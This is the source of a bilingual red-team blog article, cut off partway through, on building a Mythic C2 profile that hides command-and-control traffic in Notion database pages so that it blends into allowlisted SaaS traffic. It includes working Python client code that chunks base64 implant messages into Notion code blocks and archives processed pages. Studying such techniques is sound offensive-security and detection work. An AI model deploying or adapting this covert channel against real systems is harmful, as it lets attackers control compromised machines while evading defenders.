import Image from "next/image";
import {
  Server,
  Database,
  Code2,
  Terminal,
  Zap,
  Heart,
  ArrowLeftRight,
  Package,
  Layers,
} from "lucide-react";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p
          className={`mb-1 text-xs font-mono ${
            result ? "text-primary" : "text-muted-foreground"
          }`}
        >
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

function InfoBox({ children }: { children: React.ReactNode }) {
  return (
    <div className="my-4 rounded-lg border border-primary/30 bg-primary/5 px-5 py-4 text-sm text-muted-foreground">
      {children}
    </div>
  );
}

export const metadata = {
  title: "Quand Notion devient un canal C2 | 0xbbuddha",
  description:
    "Création d'un profil C2 Mythic qui utilise l'API Notion comme canal de communication covert. Living off Trusted Sites, architecture Mythic, implémentation Python.",
};

export default function ArticleNotionC2Page() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Article · Red Team"
        title="Quand Notion devient un canal C2"
        description={<T fr="Création d'un profil Mythic C2 qui détourne l'API Notion comme canal de communication covert. Living off Trusted Sites, pages de base de données comme vecteur de transport, et intégration complète dans le framework Mythic." en="Building a Mythic C2 profile that turns the Notion API into a covert communication channel. Living off Trusted Sites, database pages as the transport, and full integration into the Mythic framework." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Blog", href: "/blog" },
          { label: "Notion C2" },
        ]}
        stats={[
          { label: <T fr="Catégorie" en="Category" />, value: "Red Team" },
          { label: "Tags", value: "Mythic · C2 · LoTS" },
          { label: "Date", value: "2026-03-20" },
        ]}
      />

      <article className="mt-8 space-y-12">

        {/* Section personnelle */}
        <section className="rounded-lg border border-primary/20 bg-primary/5 p-6">
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Heart className="size-5 text-primary" />
            L&apos;idée
          </>} en={<><Heart className="size-5 text-primary" /> The idea</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Tout est parti d&apos;un truc simple : chercher des canaux de
            communication qui passent inaperçus. Pas parce que les outils
            classiques sont mauvais, mais parce que les équipes de défense
            s&apos;améliorent. Un agent qui fait du HTTP vers une IP louche,
            ça se détecte. Un agent qui tape{" "}
            <code className="rounded bg-muted px-1">api.notion.com</code>,
            c&apos;est une autre histoire.
          </>} en={<>It all started with something simple: looking for communication channels that go unnoticed. Not because the usual tools are bad, but because defence teams keep getting better. An agent doing HTTP to a shady IP gets caught. An agent hitting{" "} <code className="rounded bg-muted px-1">api.notion.com</code> is another story.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La technique s&apos;appelle{" "}
            <strong>Living off Trusted Sites</strong> (LoTS). Le principe :
            utiliser des services légitimes, whitelistés dans les firewalls
            d&apos;entreprise, comme infrastructure C2 : par exemple Slack,
            Teams, GitHub, OneDrive, Notion. Le trafic est chiffré en
            TLS, il se noie dans le reste du SaaS, et personne ne va bloquer
            Notion sans casser des flows métier.
          </>} en={<>The technique is called{" "} <strong>Living off Trusted Sites</strong> (LoTS). The principle: use legitimate services, allowlisted in company firewalls, as C2 infrastructure: Slack, Teams, GitHub, OneDrive, Notion. The traffic is TLS-encrypted, it blends into the rest of the SaaS noise, and nobody is going to block Notion without breaking business workflows.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            J&apos;avais déjà vu des implémentations similaires sur d&apos;autres
            frameworks. L&apos;idée de le faire pour{" "}
            <strong>Mythic</strong> m&apos;intéressait surtout pour comprendre
            comment le système de profils C2 fonctionne vraiment de
            l&apos;intérieur. Coder le profil était le meilleur moyen
            d&apos;apprendre.
          </>} en={<>I&apos;d already seen similar implementations for other frameworks. Doing it for{" "} <strong>Mythic</strong> mostly interested me as a way to understand how its C2 profile system really works from the inside. Writing the profile was the best way to learn.</>} /></p>
          <p className="text-muted-foreground"><T fr={<>
            Résultat : un container Docker qui poll une base de données Notion
            à intervalles réguliers et fait le pont avec le serveur Mythic.
            Toute la communication passe par des pages Notion. Depuis
            l&apos;extérieur, c&apos;est juste quelqu&apos;un qui utilise
            l&apos;API.
          </>} en={<>The result: a Docker container that polls a Notion database at regular intervals and bridges it to the Mythic server. All communication goes through Notion pages. From the outside, it&apos;s just someone using the API.</>} /></p>
        </section>

        {/* Sommaire */}
        <section className="rounded-lg border border-border bg-card p-6">
          <h2 className="mb-3 font-mono text-sm font-semibold text-primary tracking-wide"><T fr={<>
            Sommaire
          </>} en={<>Contents</>} /></h2>
          <ol className="list-decimal list-inside space-y-1 text-sm text-muted-foreground font-mono">
            <li><T fr={<>C&apos;est quoi un profil C2 Mythic ?</>} en={<>What is a Mythic C2 profile?</>} /></li>
            <li><T fr={<>Design du canal : comment les messages transitent</>} en={<>Channel design: how messages travel</>} /></li>
            <li><T fr={<>Setup Notion : intégration, base de données, propriétés</>} en={<>Notion setup: integration, database, properties</>} /></li>
            <li><T fr={<>notion_client.py : le client API</>} en={<>notion_client.py: the API client</>} /></li>
            <li><T fr={<>main.py : la boucle de polling côté serveur</>} en={<>main.py: the server-side polling loop</>} /></li>
            <li><T fr={<>Notion.py : la classe C2Profile Mythic</>} en={<>Notion.py: the Mythic C2Profile class</>} /></li>
            <li><T fr={<>Installation dans Mythic</>} en={<>Installing it in Mythic</>} /></li>
            <li><T fr={<>Limitations et considérations OPSEC</>} en={<>Limitations and OPSEC considerations</>} /></li>
          </ol>
        </section>

        {/* 1. Architecture Mythic */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Layers className="size-5 text-primary" />
            1. C&apos;est quoi un profil C2 Mythic ?
          </>} en={<><Layers className="size-5 text-primary" /> 1. What is a Mythic C2 profile?</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Mythic est un framework C2 modulaire développé par{" "}
            <strong>its-a-feature</strong>. Son architecture repose sur des
            conteneurs Docker indépendants qui communiquent via RabbitMQ. Chaque
            composant (agent, profil C2, service de traduction) tourne dans
            son propre container et parle à Mythic via une interface bien
            définie.
          </>} en={<>Mythic is a modular C2 framework developed by{" "} <strong>its-a-feature</strong>. Its architecture is built on independent Docker containers that talk over RabbitMQ. Each component (agent, C2 profile, translation service) runs in its own container and talks to Mythic through a well-defined interface.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Un <strong>profil C2</strong> dans Mythic, c&apos;est le composant
            qui s&apos;occupe du transport. Le serveur Mythic ne sait pas comment
            un agent communique : HTTP, DNS, Slack, peu importe. C&apos;est le
            profil C2 qui reçoit les données brutes de l&apos;agent, les
            transmet au serveur Mythic via son API interne, récupère la réponse,
            et la renvoie à l&apos;agent. Le profil est donc un <em>proxy</em>{" "}
            entre le canal de communication choisi et le cœur de Mythic.
          </>} en={<>A <strong>C2 profile</strong> in Mythic is the component in charge of transport. The Mythic server doesn&apos;t know how an agent communicates: HTTP, DNS, Slack, whatever. The C2 profile receives the agent&apos;s raw data, passes it to the Mythic server through its internal API, gets the response, and sends it back to the agent. So the profile is a <em>proxy</em>{" "} between the chosen communication channel and Mythic&apos;s core.</>} /></p>
          <InfoBox><T fr={<>
            <strong>mythic_container</strong> : la bibliothèque Python fournie
            par Mythic pour créer des profils C2. Elle expose les classes de
            base, les types de paramètres, et le service qui connecte le
            container à l&apos;orchestrateur Mythic via RabbitMQ.
          </>} en={<><strong>mythic_container</strong>: the Python library Mythic provides to build C2 profiles. It exposes the base classes, the parameter types, and the service that connects the container to the Mythic orchestrator over RabbitMQ.</>} /></InfoBox>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Concrètement, un profil C2 Mythic c&apos;est :
          </>} en={<>In practice, a Mythic C2 profile is:</>} /></p>
          <ul className="list-disc list-inside space-y-2 text-sm text-muted-foreground mb-4">
            <li><T fr={<>
              Un <strong>Dockerfile</strong> qui décrit le container
            </>} en={<>A <strong>Dockerfile</strong> that describes the container</>} /></li>
            <li><T fr={<>
              Une classe Python qui hérite de{" "}
              <code className="rounded bg-muted px-1">C2Profile</code> avec les
              paramètres exposés dans l&apos;UI Mythic
            </>} en={<>A Python class inheriting from{" "} <code className="rounded bg-muted px-1">C2Profile</code> with the parameters shown in the Mythic UI</>} /></li>
            <li><T fr={<>
              Un <strong>script serveur</strong> qui tourne en permanence et
              fait le vrai travail de transport
            </>} en={<>A <strong>server script</strong> that runs all the time and does the actual transport work</>} /></li>
          </ul>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Quand Mythic démarre le container, il écrit un{" "}
            <code className="rounded bg-muted px-1">config.json</code> avec les
            paramètres configurés dans l&apos;UI, puis lance le script serveur.
            Le script lit ce config et démarre sa boucle de travail.
          </>} en={<>When Mythic starts the container, it writes a{" "} <code className="rounded bg-muted px-1">config.json</code> with the parameters set in the UI, then launches the server script. The script reads that config and starts its work loop.</>} /></p>
          <CodeBlock title="Architecture globale">
{`Agent                    Notion (SaaS)              C2 Container           Mythic Server
  │                           │                           │                        │
  ├── POST /v1/pages ────────►│                           │                        │
  │   direction=in            │◄── query (direction=in) ──┤                        │
  │   base64(données)         │    processed=false        │                        │
  │                           │                           ├── POST /agent_msg ────►│
  │                           │                           │◄── réponse chiffrée ───┤
  │                           │◄── POST /v1/pages ────────┤                        │
  │                           │    direction=out          │                        │
  │                           │◄── PATCH /v1/pages/{id} ──┤ mark_processed         │
  │                           │    processed=true,archived│ (page direction=in)    │
  │◄── query (direction=out) ─┤                           │                        │
  │    processed=false        │                           │                        │
  ├── PATCH /v1/pages/{id} ──►│                           │                        │
  │   processed=true          │                           │                        │
  │                           │◄── PATCH /v1/pages/{id} ──┤ archive_page           │
  │                           │    archived=true          │ (cleanup direction=out)│`}
          </CodeBlock>
        </section>

        {/* 2. Design du canal */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <ArrowLeftRight className="size-5 text-primary" />
            2. Design du canal
          </>} en={<><ArrowLeftRight className="size-5 text-primary" /> 2. Channel design</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La première question à résoudre : comment faire transiter des
            messages binaires arbitraires via Notion ? L&apos;API Notion expose
            des bases de données et des pages, pas un canal de messages. Il
            faut donc modéliser la communication C2 avec ces primitives.
          </>} en={<>The first question to solve: how do you move arbitrary binary messages through Notion? The Notion API exposes databases and pages, not a message channel. So C2 communication has to be modelled with those primitives.</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Une page = un message
          </>} en={<>One page = one message</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Chaque message C2 devient une page dans une base de données Notion
            partagée. La direction du message est stockée dans une propriété{" "}
            <code className="rounded bg-muted px-1">Select</code> :{" "}
            <code className="rounded bg-muted px-1">in</code> pour agent→serveur,{" "}
            <code className="rounded bg-muted px-1">out</code> pour serveur→agent.
            Une propriété{" "}
            <code className="rounded bg-muted px-1">processed</code> (checkbox)
            marque les messages déjà traités. Le payload, lui, ne peut pas aller
            dans une propriété texte.
          </>} en={<>Every C2 message becomes a page in a shared Notion database. The message direction is stored in a{" "} <code className="rounded bg-muted px-1">Select</code> property:{" "} <code className="rounded bg-muted px-1">in</code> for agent→server,{" "} <code className="rounded bg-muted px-1">out</code> for server→agent. A{" "} <code className="rounded bg-muted px-1">processed</code> property (checkbox) marks messages already handled. The payload itself can&apos;t go in a text property.</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Le problème de la limite des 2000 caractères
          </>} en={<>The 2000-character limit problem</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            L&apos;API Notion plafonne les propriétés de type texte à{" "}
            <strong>2000 caractères</strong>. Or un message C2 peut facilement
            dépasser ça, notamment lors de l&apos;enrôlement (checkin) ou du
            retour d&apos;une commande avec un output conséquent. Stocker le
            payload dans une propriété texte est donc exclu.
          </>} en={<>The Notion API caps text properties at{" "} <strong>2000 characters</strong>. A C2 message can easily go past that, especially at enrolment (checkin) or when a command returns a lot of output. So storing the payload in a text property is out.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La solution : stocker le payload dans le <strong>corps de la page</strong>,
            sous forme de blocs{" "}
            <code className="rounded bg-muted px-1">code</code>. Les blocs de
            code sont aussi limités à 2000 chars, mais rien n&apos;empêche
            d&apos;en créer plusieurs. Le payload est encodé en base64 puis
            découpé en chunks de 1800 caractères, chaque chunk dans son propre
            bloc. La lecture reconstruit la chaîne en concaténant les blocs dans
            l&apos;ordre.
          </>} en={<>The fix: store the payload in the <strong>page body</strong>, as{" "} <code className="rounded bg-muted px-1">code</code> blocks. Code blocks are also limited to 2000 chars, but nothing stops you from creating several. The payload is base64-encoded then cut into 1800-character chunks, each in its own block. Reading rebuilds the string by joining the blocks in order.</>} /></p>
          <CodeBlock title={<T fr="Chunking du payload" en="Payload chunking" />}>
{`encoded = base64.b64encode(data).decode()
CHUNK_SIZE = 1800

chunks = [encoded[i : i + CHUNK_SIZE] for i in range(0, len(encoded), CHUNK_SIZE)]

# Chaque chunk → un bloc "code" dans le corps de la page Notion
children = [
    {
        "object": "block",
        "type": "code",
        "code": {
            "language": "plain text",
            "rich_text": [{"type": "text", "text": {"content": chunk}}],
        },
    }
    for chunk in chunks
]`}
          </CodeBlock>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Cycle de vie d&apos;un message
          </>} en={<>Life of a message</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La boucle est simple : le container poll les pages{" "}
            <code className="rounded bg-muted px-1">direction=in</code> non
            traitées, les transmet à Mythic, poste la réponse en{" "}
            <code className="rounded bg-muted px-1">direction=out</code>, puis
            archive les pages traitées. Les pages archivées disparaissent de la
            vue de la base de données, elles ne s&apos;accumulent pas.
            L&apos;agent côté implant fait l&apos;inverse : il crée des pages{" "}
            <code className="rounded bg-muted px-1">in</code> et poll les pages{" "}
            <code className="rounded bg-muted px-1">out</code> qui lui sont
            destinées via son{" "}
            <code className="rounded bg-muted px-1">agent_id</code>.
          </>} en={<>The loop is simple: the container polls unprocessed{" "} <code className="rounded bg-muted px-1">direction=in</code> pages, passes them to Mythic, posts the response as{" "} <code className="rounded bg-muted px-1">direction=out</code>, then archives the handled pages. Archived pages disappear from the database view, so they don&apos;t pile up. The agent on the implant side does the reverse: it creates{" "} <code className="rounded bg-muted px-1">in</code> pages and polls the{" "} <code className="rounded bg-muted px-1">out</code> pages meant for it, using its{" "} <code className="rounded bg-muted px-1">agent_id</code>.</>} /></p>
        </section>

        {/* 3. Setup Notion */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            3. Setup Notion
          </>} en={<><Database className="size-5 text-primary" /> 3. Notion setup</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Avant de coder quoi que ce soit, il faut préparer le côté Notion.
            Deux choses : une <strong>intégration</strong> (pour avoir un token
            API) et une <strong>base de données</strong> (qui servira de
            messagerie).
          </>} en={<>Before writing any code, the Notion side needs to be ready. Two things: an <strong>integration</strong> (to get an API token) and a <strong>database</strong> (which will be the mailbox).</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Créer l&apos;intégration
          </>} en={<>Creating the integration</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Sur{" "}
            <code className="rounded bg-muted px-1">notion.so/my-integrations</code>
            , créer une nouvelle intégration interne. Le token généré commence
            par <code className="rounded bg-muted px-1">ntn_</code> (ou{" "}
            <code className="rounded bg-muted px-1">secret_</code> pour les
            anciens tokens). C&apos;est ce token qui sera passé en paramètre
            à Mythic.
          </>} en={<>On{" "} <code className="rounded bg-muted px-1">notion.so/my-integrations</code> , create a new internal integration. The generated token starts with <code className="rounded bg-muted px-1">ntn_</code> (or{" "} <code className="rounded bg-muted px-1">secret_</code> for older tokens). That&apos;s the token you pass to Mythic as a parameter.</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Créer la base de données
          </>} en={<>Creating the database</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La base de données doit avoir exactement ces propriétés :
          </>} en={<>The database needs exactly these properties:</>} /></p>
          <div className="overflow-x-auto my-4">
            <table className="w-full text-sm font-mono border-collapse">
              <thead>
                <tr className="border-b border-border">
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold"><T fr={<>Propriété</>} en={<>Property</>} /></th>
                  <th className="text-left py-2 pr-4 text-muted-foreground font-semibold"><T fr={<>Type Notion</>} en={<>Notion type</>} /></th>
                  <th className="text-left py-2 text-muted-foreground font-semibold"><T fr={<>Rôle</>} en={<>Role</>} /></th>
                </tr>
              </thead>
              <tbody className="text-muted-foreground">
                <tr className="border-b border-border/50">
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">uuid</code></td>
                  <td className="py-2 pr-4">Title</td>
                  <td className="py-2"><T fr={<>Identifiant unique du message (UUID v4)</>} en={<>Unique message ID (UUID v4)</>} /></td>
                </tr>
                <tr className="border-b border-border/50">
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">direction</code></td>
                  <td className="py-2 pr-4">Select</td>
                  <td className="py-2"><T fr={<>Options : <code className="rounded bg-muted px-1">in</code> ou <code className="rounded bg-muted px-1">out</code></>} en={<>Options: <code className="rounded bg-muted px-1">in</code> or <code className="rounded bg-muted px-1">out</code></>} /></td>
                </tr>
                <tr className="border-b border-border/50">
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">agent_id</code></td>
                  <td className="py-2 pr-4">Text</td>
                  <td className="py-2"><T fr={<>UUID de l&apos;agent concerné</>} en={<>UUID of the agent involved</>} /></td>
                </tr>
                <tr className="border-b border-border/50">
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">processed</code></td>
                  <td className="py-2 pr-4">Checkbox</td>
                  <td className="py-2"><T fr={<>Coché une fois le message consommé</>} en={<>Ticked once the message has been consumed</>} /></td>
                </tr>
                <tr>
                  <td className="py-2 pr-4"><code className="rounded bg-muted px-1">size</code></td>
                  <td className="py-2 pr-4">Number</td>
                  <td className="py-2"><T fr={<>Taille du payload décodé en octets</>} en={<>Size of the decoded payload in bytes</>} /></td>
                </tr>
              </tbody>
            </table>
          </div>
          <div className="my-6">
            <Image
              src="/notion-db-example.png"
              alt="Base de données Notion : exemple d'une page créée avec direction=out"
              width={1536}
              height={300}
              className="rounded-lg border border-border w-full"
            />
            <p className="mt-2 text-xs text-muted-foreground font-mono text-center"><T fr={<>
              Vue de la base de données Notion avec une page <code className="rounded bg-muted px-1">direction=out</code> créée par le serveur
            </>} en={<>View of the Notion database with a <code className="rounded bg-muted px-1">direction=out</code> page created by the server</>} /></p>
          </div>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La propriété{" "}
            <code className="rounded bg-muted px-1">created_time</code> est
            ajoutée automatiquement par Notion, utile pour trier
            les messages par ordre d&apos;arrivée lors des queries.
          </>} en={<>The{" "} <code className="rounded bg-muted px-1">created_time</code> property is added automatically by Notion, handy for sorting messages by arrival order in queries.</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Partager la base avec l&apos;intégration
          </>} en={<>Sharing the database with the integration</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Ouvrir la base de données → <strong>Share</strong> → inviter
            l&apos;intégration. Sans ça, le token n&apos;a aucun accès à la
            base et toutes les requêtes retournent une 404.
          </>} en={<>Open the database → <strong>Share</strong> → invite the integration. Without that, the token has no access to the database and every request returns a 404.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le <strong>database ID</strong> se récupère dans l&apos;URL Notion :
          </>} en={<>The <strong>database ID</strong> comes from the Notion URL:</>} /></p>
          <CodeBlock title={<T fr="Format de l'URL Notion" en="Notion URL format" />}>
{`https://notion.so/your-workspace/xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx?v=...
                                  ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
                                  32 caractères = database ID`}
          </CodeBlock>
        </section>

        {/* 4. notion_client.py */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Code2 className="size-5 text-primary" />
            4. notion_client.py : Le client API
          </>} en={<><Code2 className="size-5 text-primary" /> 4. notion_client.py: the API client</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            C&apos;est la couche d&apos;abstraction sur l&apos;API Notion. Toutes
            les interactions avec Notion passent par là : création de pages,
            queries, lecture des blocs, marquage comme traité, archivage. Le
            reste du code ne connaît pas l&apos;API Notion, il appelle juste
            ces méthodes.
          </>} en={<>This is the abstraction layer over the Notion API. Every interaction with Notion goes through it: creating pages, queries, reading blocks, marking as processed, archiving. The rest of the code doesn&apos;t know about the Notion API, it just calls these methods.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La classe utilise{" "}
            <code className="rounded bg-muted px-1">httpx</code> en mode async,
            cohérent avec la boucle asyncio du serveur. Tous les appels API sont
            faits avec un timeout de 30s, suffisant pour l&apos;API Notion qui
            est assez réactive, mais suffisamment court pour ne pas bloquer la
            boucle si le réseau est capricieux.
          </>} en={<>The class uses{" "} <code className="rounded bg-muted px-1">httpx</code> in async mode, consistent with the server&apos;s asyncio loop. Every API call has a 30s timeout: plenty for the Notion API, which is fairly responsive, but short enough not to block the loop if the network acts up.</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Créer un message : create_message()
          </>} en={<>Creating a message: create_message()</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Encode les données brutes en base64, découpe en chunks de 1800 chars,
            crée une page dans la base avec les bonnes propriétés, et place les
            chunks dans des blocs{" "}
            <code className="rounded bg-muted px-1">code</code> dans le corps.
            Cette méthode est fournie comme référence pour l&apos;agent côté
            implant : le serveur lui n&apos;appelle pas{" "}
            <code className="rounded bg-muted px-1">create_message()</code>, il
            utilise{" "}
            <code className="rounded bg-muted px-1">create_response_page()</code>{" "}
            pour les pages <code className="rounded bg-muted px-1">direction=out</code>.
          </>} en={<>Base64-encodes the raw data, cuts it into 1800-char chunks, creates a page in the database with the right properties, and puts the chunks in{" "} <code className="rounded bg-muted px-1">code</code> blocks in the body. This method is there as a reference for the implant-side agent: the server itself doesn&apos;t call{" "} <code className="rounded bg-muted px-1">create_message()</code>, it uses{" "} <code className="rounded bg-muted px-1">create_response_page()</code>{" "} for <code className="rounded bg-muted px-1">direction=out</code> pages.</>} /></p>
          <CodeBlock title="notion_client.py : create_message()">
{`async def create_message(self, agent_id: str, data: bytes, direction: str) -> str:
    encoded = base64.b64encode(data).decode()
    chunks = [encoded[i : i + CHUNK_SIZE] for i in range(0, len(encoded), CHUNK_SIZE)]

    children = [
        {
            "object": "block",
            "type": "code",
            "code": {
                "language": "plain text",
                "rich_text": [{"type": "text", "text": {"content": chunk}}],
            },
        }
        for chunk in chunks
    ]

    payload = {
        "parent": {"database_id": self.database_id},
        "properties": {
            "uuid":      {"title": [{"text": {"content": str(uuid.uuid4())}}]},
            "direction": {"select": {"name": direction}},
            "agent_id":  {"rich_text": [{"text": {"content": agent_id}}]},
            "processed": {"checkbox": False},
            "size":      {"number": len(data)},
        },
        "children": children,
    }

    async with httpx.AsyncClient() as client:
        resp = await client.post(
            f"{NOTION_API_BASE}/pages",
            headers=self.headers,
            json=payload,
            timeout=30.0,
        )
        resp.raise_for_status()
        return resp.json()["id"]`}
          </CodeBlock>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Lire un message : read_message_data()
          </>} en={<>Reading a message: read_message_data()</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Récupère les blocs enfants de la page, concatène le contenu des
            blocs de type{" "}
            <code className="rounded bg-muted px-1">code</code> dans l&apos;ordre,
            et retourne la chaîne base64 encodée en UTF-8. C&apos;est exactement
            ce format que Mythic attend sur son endpoint{" "}
            <code className="rounded bg-muted px-1">/agent_message</code>.
          </>} en={<>Fetches the page&apos;s child blocks, joins the content of the{" "} <code className="rounded bg-muted px-1">code</code> blocks in order, and returns the base64 string encoded as UTF-8. That&apos;s exactly the format Mythic expects on its{" "} <code className="rounded bg-muted px-1">/agent_message</code> endpoint.</>} /></p>
          <CodeBlock title="notion_client.py : read_message_data()">
{`async def read_message_data(self, page_id: str) -> bytes:
    async with httpx.AsyncClient() as client:
        resp = await client.get(
            f"{NOTION_API_BASE}/blocks/{page_id}/children",
            headers=self.headers,
            timeout=30.0,
        )
        resp.raise_for_status()
        blocks = resp.json().get("results", [])

    encoded = ""
    for block in blocks:
        if block.get("type") == "code":
            for rt in block["code"].get("rich_text", []):
                encoded += rt["text"]["content"]

    return encoded.encode("utf-8")`}
          </CodeBlock>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Marquer comme traité : mark_processed()
          </>} en={<>Marking as processed: mark_processed()</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Un PATCH sur la page pour cocher{" "}
            <code className="rounded bg-muted px-1">processed</code> et passer
            la page en archivée. Pages archivées = invisibles dans la vue de la
            base, mais accessibles via l&apos;API si besoin. C&apos;est le
            nettoyage automatique pour éviter que la base s&apos;accumule.
          </>} en={<>A PATCH on the page to tick{" "} <code className="rounded bg-muted px-1">processed</code> and archive the page. Archived pages = invisible in the database view, but still reachable through the API if needed. That&apos;s the automatic cleanup that keeps the database from filling up.</>} /></p>
          <CodeBlock title="notion_client.py : mark_processed()">
{`async def mark_processed(self, page_id: str) -> None:
    async with httpx.AsyncClient() as client:
        resp = await client.patch(
            f"{NOTION_API_BASE}/pages/{page_id}",
            headers=self.headers,
            json={
                "properties": {"processed": {"checkbox": True}},
                "archived": True,
            },
            timeout=30.0,
        )
        resp.raise_for_status()`}
          </CodeBlock>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Un détail sur les réponses serveur : create_response_page()
          </>} en={<>A detail about server responses: create_response_page()</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Pour les messages direction{" "}
            <code className="rounded bg-muted px-1">out</code> (réponse
            serveur→agent), Mythic retourne directement du base64. Il ne faut
            pas ré-encoder. La méthode{" "}
            <code className="rounded bg-muted px-1">create_response_page()</code>{" "}
            stocke donc le base64 brut tel quel dans les blocs, sans passer par{" "}
            <code className="rounded bg-muted px-1">base64.b64encode()</code>.
            L&apos;agent côté implant lira cette chaîne directement, sans
            décodage supplémentaire à cette couche. C&apos;est un point qui
            m&apos;a coûté du debug au départ : deux couches de base64 et
            Mythic ne reconnaît plus le message.
          </>} en={<>For{" "} <code className="rounded bg-muted px-1">out</code> messages (server→agent responses), Mythic already returns base64. You must not encode it again. So the{" "} <code className="rounded bg-muted px-1">create_response_page()</code>{" "} method stores the raw base64 as is in the blocks, without going through{" "} <code className="rounded bg-muted px-1">base64.b64encode()</code>. The implant-side agent reads that string directly, with no extra decoding at this layer. This one cost me some debugging at first: two layers of base64 and Mythic no longer recognises the message.</>} /></p>
        </section>

        {/* 5. main.py */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Server className="size-5 text-primary" />
            5. main.py : La boucle de polling
          </>} en={<><Server className="size-5 text-primary" /> 5. main.py: the polling loop</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            C&apos;est le script qui tourne en permanence dans le container.
            Trois responsabilités : charger la configuration, faire le pont avec
            Mythic, et gérer le nettoyage des pages traitées.
          </>} en={<>This is the script that runs all the time in the container. Three jobs: load the configuration, bridge to Mythic, and clean up processed pages.</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Chargement de la config
          </>} en={<>Loading the config</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Mythic écrit le{" "}
            <code className="rounded bg-muted px-1">config.json</code> au
            démarrage du container, dans le même répertoire que{" "}
            <code className="rounded bg-muted px-1">main.py</code>. La fonction{" "}
            <code className="rounded bg-muted px-1">load_config()</code> gère
            deux cas : le fichier existe (production) ou non (dev local, avec
            les variables d&apos;environnement comme fallback).
          </>} en={<>Mythic writes{" "} <code className="rounded bg-muted px-1">config.json</code> when the container starts, in the same directory as{" "} <code className="rounded bg-muted px-1">main.py</code>. The{" "} <code className="rounded bg-muted px-1">load_config()</code> function handles two cases: the file exists (production) or it doesn&apos;t (local dev, with environment variables as a fallback).</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Mythic peut aussi wrapper les paramètres sous une clé{" "}
            <code className="rounded bg-muted px-1">instances</code>, un détail
            de l&apos;implémentation de{" "}
            <code className="rounded bg-muted px-1">mythic-cli</code> selon la
            version. Le code le gère explicitement.
          </>} en={<>Mythic can also wrap the parameters under an{" "} <code className="rounded bg-muted px-1">instances</code> key, an implementation detail of{" "} <code className="rounded bg-muted px-1">mythic-cli</code> depending on the version. The code handles it explicitly.</>} /></p>
          <CodeBlock title="main.py : load_config()">
{`def load_config() -> dict:
    config_path = Path(__file__).parent / "config.json"
    if config_path.exists():
        with open(config_path) as f:
            data = json.load(f)
        # Mythic wraps parfois les params sous "instances"
